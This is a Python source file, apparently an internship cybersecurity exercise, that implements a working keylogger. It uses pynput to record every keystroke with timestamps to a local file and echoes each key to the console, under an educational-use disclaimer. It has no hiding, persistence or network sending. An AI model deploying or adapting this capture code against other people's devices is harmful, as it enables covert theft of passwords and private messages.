"""
Basic Keylogger
SkillCraft Technology - Cybersecurity Internship - Task 4

DISCLAIMER:
  This keylogger is strictly for educational purposes only.
  It demonstrates how keystrokes can be captured programmatically.
  Never use keyloggers without explicit consent of the device owner.
  Unauthorized use is illegal and unethical.

Features:
  - Logs all key presses with timestamps
  - Saves log to a local file (keylog.txt)
  - Graceful stop on pressing Escape key or Ctrl+C

Requirements:
  pip install pynput

Author: Hamsini
"""

from pynput import keyboard
from datetime import datetime
import os


# Output log file
LOG_FILE = "keylog.txt"


def format_key(key):
    """
    Converts a pynput key object to a readable string.

    Args:
        key: pynput KeyCode or Key object.

    Returns:
        str: Human-readable key name.
    """
    try:
        # Regular character key
        return key.char
    except AttributeError:
        # Special key (Enter, Space, Backspace, etc.)
        special_map = {
            "Key.space":     "[SPACE]",
            "Key.enter":     "[ENTER]",
            "Key.backspace": "[BACKSPACE]",
            "Key.tab":       "[TAB]",
            "Key.shift":     "[SHIFT]",
            "Key.shift_r":   "[SHIFT_R]",
            "Key.ctrl_l":    "[CTRL_L]",
            "Key.ctrl_r":    "[CTRL_R]",
            "Key.alt_l":     "[ALT_L]",
            "Key.alt_r":     "[ALT_R]",
            "Key.caps_lock": "[CAPS_LOCK]",
            "Key.esc":       "[ESC]",
            "Key.delete":    "[DELETE]",
            "Key.up":        "[UP]",
            "Key.down":      "[DOWN]",
            "Key.left":      "[LEFT]",
            "Key.right":     "[RIGHT]",
        }
        key_str = str(key)
        return special_map.get(key_str, f"[{key_str.upper()}]")


def log_key(key_str):
    """
    Appends a key press entry with timestamp to the log file.

    Args:
        key_str (str): The formatted key string to log.
    """
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    entry = f"[{timestamp}] {key_str}\n"

    with open(LOG_FILE, "a") as f:
        f.write(entry)

    # Also print to console so the user sees it live
    print(entry.strip())


def on_press(key):
    """
    Callback function called on every key press event.
    Stops listener if Escape is pressed.
    """
    key_str = format_key(key)
    log_key(key_str)

    # Stop on Escape
    if key == keyboard.Key.esc:
        print("\n[*] Escape pressed. Stopping keylogger...")
        return False  # returning False stops the listener


def start_keylogger():
    """
    Starts the keylogger and blocks until Escape is pressed or Ctrl+C.
    """
    print("\n" + "=" * 50)
    print("   BASIC KEYLOGGER - SCT_CS_4")
    print("   SkillCraft Cybersecurity Internship")
    print("=" * 50)
    print("[!] DISCLAIMER: For educational use only.")
    print(f"[*] Logging keystrokes to: {os.path.abspath(LOG_FILE)}")
    print("[*] Press ESC to stop.\n")
    print("-" * 50)

    # Write a session header to the log file
    with open(LOG_FILE, "a") as f:
        f.write(f"\n--- Session started at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} ---\n")

    try:
        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()
    except KeyboardInterrupt:
        print("\n[*] Ctrl+C detected. Stopping keylogger...")

    # Write session end marker
    with open(LOG_FILE, "a") as f:
        f.write(f"--- Session ended at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} ---\n")

    print(f"\n[+] Keylog saved to: {os.path.abspath(LOG_FILE)}")


if __name__ == "__main__":
    start_keylogger()
